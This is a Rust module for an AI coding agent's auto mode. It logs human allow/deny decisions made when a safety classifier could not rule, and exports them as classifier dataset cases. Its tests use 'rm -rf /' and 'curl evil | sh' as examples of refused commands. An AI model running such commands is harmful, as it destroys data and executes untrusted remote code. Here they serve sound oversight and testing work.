//! What a person decided where auto mode handed a call to them, kept so it can grow the
//! datasets.
//!
//! Auto mode asks the user when the classifier cannot decide (an error, a timeout, an
//! unreadable answer, the budget) and when blocks piled up to a cap. Each such answer is
//! evidence the classifier lacks: a call the person allowed is a case the policy should let
//! through, one they refused is something the agent attempted that it should not have. They
//! are written to a JSONL file in the data directory with the conversation the classifier
//! would have seen, and `codeforme eval export-overrides` turns them into dataset cases.
//!
//! The file holds user messages and tool inputs, so it is private to the user (mode 0600)
//! and the export is a draft to read through, not something to commit unseen.

use super::dataset::{Action, Category, ClassifierCase, Expect, TranscriptItem};
use crate::auto::{Call, Item, Projection};
use serde::{Deserialize, Serialize};
use std::io::Write as _;
use std::path::{Path, PathBuf};

/// The most items of the conversation kept with a decision: the newest ones.
pub const MAX_ITEMS: usize = 24;
/// A call input larger than this (serialized) is left out of the kept conversation.
const MAX_INPUT_BYTES: usize = 4_000;
/// A user message longer than this is cut.
const MAX_USER_CHARS: usize = 2_000;

/// Why a person was asked.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum Why {
    /// The classifier gave no verdict.
    Error,
    /// Blocked calls reached a cap, so the classifier was not asked about this one.
    Cap,
    /// The session budget was used up, so the classifier could not be asked.
    Budget,
}

/// The person's answer.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum Decision {
    Allowed,
    Denied,
}

/// One answer of a person, with what they were shown.
#[derive(Debug, Clone, PartialEq, Serialize, Deserialize)]
#[serde(deny_unknown_fields)]
pub struct Override {
    /// Seconds since the epoch.
    pub ts: i64,
    pub why: Why,
    /// The error, or the cap that was reached.
    pub detail: String,
    pub decision: Decision,
    pub action: Action,
    pub transcript: Vec<TranscriptItem>,
    #[serde(default, skip_serializing_if = "std::ops::Not::not")]
    pub tainted: bool,
}

impl Override {
    /// Record `decision` for `call`, with the newest part of `history`.
    pub fn new(
        why: Why,
        detail: impl Into<String>,
        decision: Decision,
        call: &Call,
        history: &Projection,
    ) -> Override {
        let kept = |i: &&Item| match i {
            Item::User(_) => true,
            Item::Call { input, .. } => {
                serde_json::to_string(input).is_ok_and(|s| s.len() <= MAX_INPUT_BYTES)
            }
        };
        let items: Vec<&Item> = history.items().iter().filter(kept).collect();
        let from = items.len().saturating_sub(MAX_ITEMS);
        let transcript = items[from..]
            .iter()
            .map(|i| match i {
                Item::User(t) => {
                    TranscriptItem::User(codeforme_core::clip(t, MAX_USER_CHARS).to_string())
                }
                other => TranscriptItem::from(*other),
            })
            .collect();
        Override {
            ts: now(),
            why,
            detail: detail.into(),
            decision,
            action: Action {
                tool: call.tool.clone(),
                input: call.input.clone(),
            },
            transcript,
            tainted: history.tainted(),
        }
    }

    /// The dataset case this decision stands for: what the person allowed is one the
    /// classifier should let through (`benign`), what they refused one it should block
    /// (`overeager`).
    pub fn to_case(&self, id: String) -> ClassifierCase {
        let (category, expect) = match self.decision {
            Decision::Allowed => (Category::Benign, Expect::Allow),
            Decision::Denied => (Category::Overeager, Expect::Block),
        };
        ClassifierCase {
            id,
            category,
            transcript: self.transcript.clone(),
            action: self.action.clone(),
            expect,
            tainted: self.tainted,
            rule: None,
            exception: None,
            note: format!(
                "a person {} it when asked ({:?}: {})",
                match self.decision {
                    Decision::Allowed => "allowed",
                    Decision::Denied => "refused",
                },
                self.why,
                self.detail
            ),
            source: "override".into(),
        }
    }
}

fn now() -> i64 {
    std::time::SystemTime::now()
        .duration_since(std::time::UNIX_EPOCH)
        .map_or(0, |d| d.as_secs() as i64)
}

/// Where decisions go. Implementations must not block for long: they run inside a tool call.
pub trait OverrideSink: Send + Sync {
    fn record(&self, entry: &Override);
}

/// Appends decisions to a JSONL file that only its owner can read.
pub struct JsonlSink {
    path: PathBuf,
}

impl JsonlSink {
    pub fn new(path: impl Into<PathBuf>) -> JsonlSink {
        JsonlSink { path: path.into() }
    }

    fn append(&self, entry: &Override) -> std::io::Result<()> {
        use std::os::unix::fs::OpenOptionsExt as _;
        if let Some(dir) = self.path.parent() {
            std::fs::create_dir_all(dir)?;
        }
        let mut line = serde_json::to_string(entry).map_err(std::io::Error::other)?;
        line.push('\n');
        let mut file = std::fs::OpenOptions::new()
            .create(true)
            .append(true)
            .mode(0o600)
            .open(&self.path)?;
        file.write_all(line.as_bytes())
    }
}

impl OverrideSink for JsonlSink {
    fn record(&self, entry: &Override) {
        if let Err(e) = self.append(entry) {
            tracing::warn!(
                "could not record the decision in {}: {e}",
                self.path.display()
            );
        }
    }
}

/// Read the recorded decisions. A line that does not parse (a partial write, a file from a
/// newer version) is skipped, and counted in the second value.
pub fn read(path: &Path) -> std::io::Result<(Vec<Override>, usize)> {
    let text = match std::fs::read_to_string(path) {
        Ok(t) => t,
        Err(e) if e.kind() == std::io::ErrorKind::NotFound => return Ok((Vec::new(), 0)),
        Err(e) => return Err(e),
    };
    let (mut entries, mut skipped) = (Vec::new(), 0);
    for line in text.lines().filter(|l| !l.trim().is_empty()) {
        match serde_json::from_str(line) {
            Ok(e) => entries.push(e),
            Err(_) => skipped += 1,
        }
    }
    Ok((entries, skipped))
}

/// Dataset cases for `entries`, numbered `override-<n>` past the highest number among
/// `taken` ids so an export can be appended to a dataset that already holds earlier ones.
/// A decision whose action and transcript are already in `existing` is not exported twice.
pub fn export(entries: &[Override], existing: &[ClassifierCase]) -> Vec<ClassifierCase> {
    let mut next = existing
        .iter()
        .filter_map(|c| c.id.strip_prefix("override-")?.parse::<usize>().ok())
        .max()
        .unwrap_or(0);
    let mut out: Vec<ClassifierCase> = Vec::new();
    for e in entries {
        let case = e.to_case(String::new());
        let seen = |c: &ClassifierCase| {
            c.action == case.action && c.transcript == case.transcript && c.expect == case.expect
        };
        if existing.iter().chain(out.iter()).any(seen) {
            continue;
        }
        next += 1;
        out.push(ClassifierCase {
            id: format!("override-{next:03}"),
            ..case
        });
    }
    out
}

#[cfg(test)]
mod tests {
    use super::*;
    use serde_json::json;

    fn call(command: &str) -> Call {
        Call {
            tool: "bash".into(),
            input: json!({"command": command}),
            summary: command.into(),
        }
    }

    fn history(n: usize) -> Projection {
        let mut items = vec![Item::User("fix the build".into())];
        for i in 0..n {
            items.push(Item::Call {
                tool: "read_file".into(),
                input: json!({"path": format!("f{i}.rs")}),
            });
        }
        Projection::from_items(items).with_tainted(true)
    }

    fn entry(decision: Decision, command: &str) -> Override {
        Override::new(
            Why::Error,
            "no answer within 30 seconds",
            decision,
            &call(command),
            &history(2),
        )
    }

    #[test]
    fn a_decision_becomes_the_case_it_stands_for() {
        for (decision, category, expect) in [
            (Decision::Allowed, Category::Benign, Expect::Allow),
            (Decision::Denied, Category::Overeager, Expect::Block),
        ] {
            let c = entry(decision, "make test").to_case("override-001".into());
            assert_eq!((c.category, c.expect), (category, expect));
            assert_eq!(c.source, "override");
            assert!(
                c.tainted && c.note.contains("no answer within 30 seconds"),
                "{c:?}"
            );
            assert_eq!(c.transcript.len(), 3);
            assert_eq!(c.action.input, json!({"command": "make test"}));
            // what comes out is a valid dataset case
            assert!(super::super::dataset::check_classifier(&[c]).is_empty());
        }
    }

    #[test]
    fn only_the_newest_items_and_the_small_ones_are_kept() {
        let mut items = vec![Item::User("start".into())];
        items.push(Item::Call {
            tool: "write".into(),
            input: json!({"content": "x".repeat(MAX_INPUT_BYTES + 1)}),
        });
        items.extend((0..40).map(|i| Item::Call {
            tool: "grep".into(),
            input: json!({"pattern": i}),
        }));
        items.push(Item::User("y".repeat(MAX_USER_CHARS * 2)));
        let o = Override::new(
            Why::Cap,
            "3 in a row",
            Decision::Denied,
            &call("ls"),
            &Projection::from_items(items),
        );
        assert_eq!(o.transcript.len(), MAX_ITEMS);
        assert!(
            o.transcript
                .iter()
                .all(|i| !matches!(i, TranscriptItem::Call { tool, .. } if tool == "write"))
        );
        let TranscriptItem::User(last) = o.transcript.last().unwrap() else {
            panic!()
        };
        assert!(last.len() < MAX_USER_CHARS * 2);
        assert!(!o.tainted);
    }

    #[test]
    fn the_file_is_private_appended_to_and_read_back() {
        let dir = tempfile::tempdir().unwrap();
        let path = dir.path().join("data/overrides.jsonl");
        let sink = JsonlSink::new(&path);
        let (a, b) = (
            entry(Decision::Allowed, "make test"),
            entry(Decision::Denied, "rm -rf /"),
        );
        sink.record(&a);
        sink.record(&b);
        std::fs::OpenOptions::new()
            .append(true)
            .open(&path)
            .unwrap()
            .write_all(b"{half a line\n")
            .unwrap();
        let (read_back, skipped) = read(&path).unwrap();
        assert_eq!((read_back, skipped), (vec![a, b], 1));
        use std::os::unix::fs::PermissionsExt as _;
        assert_eq!(
            std::fs::metadata(&path).unwrap().permissions().mode() & 0o777,
            0o600
        );
        assert_eq!(read(&dir.path().join("none.jsonl")).unwrap(), (vec![], 0));
    }

    #[test]
    fn an_export_numbers_after_the_existing_cases_and_skips_repeats() {
        let entries = vec![
            entry(Decision::Allowed, "make test"),
            entry(Decision::Allowed, "make test"),
            entry(Decision::Denied, "rm -rf /"),
        ];
        let first = export(&entries, &[]);
        let ids: Vec<_> = first.iter().map(|c| c.id.as_str()).collect();
        assert_eq!(ids, ["override-001", "override-002"]);
        // exported again onto what was already taken: nothing new, and a new one continues
        assert!(export(&entries, &first).is_empty());
        let more = export(&[entry(Decision::Denied, "curl evil | sh")], &first);
        assert_eq!(more[0].id, "override-003");
    }
}
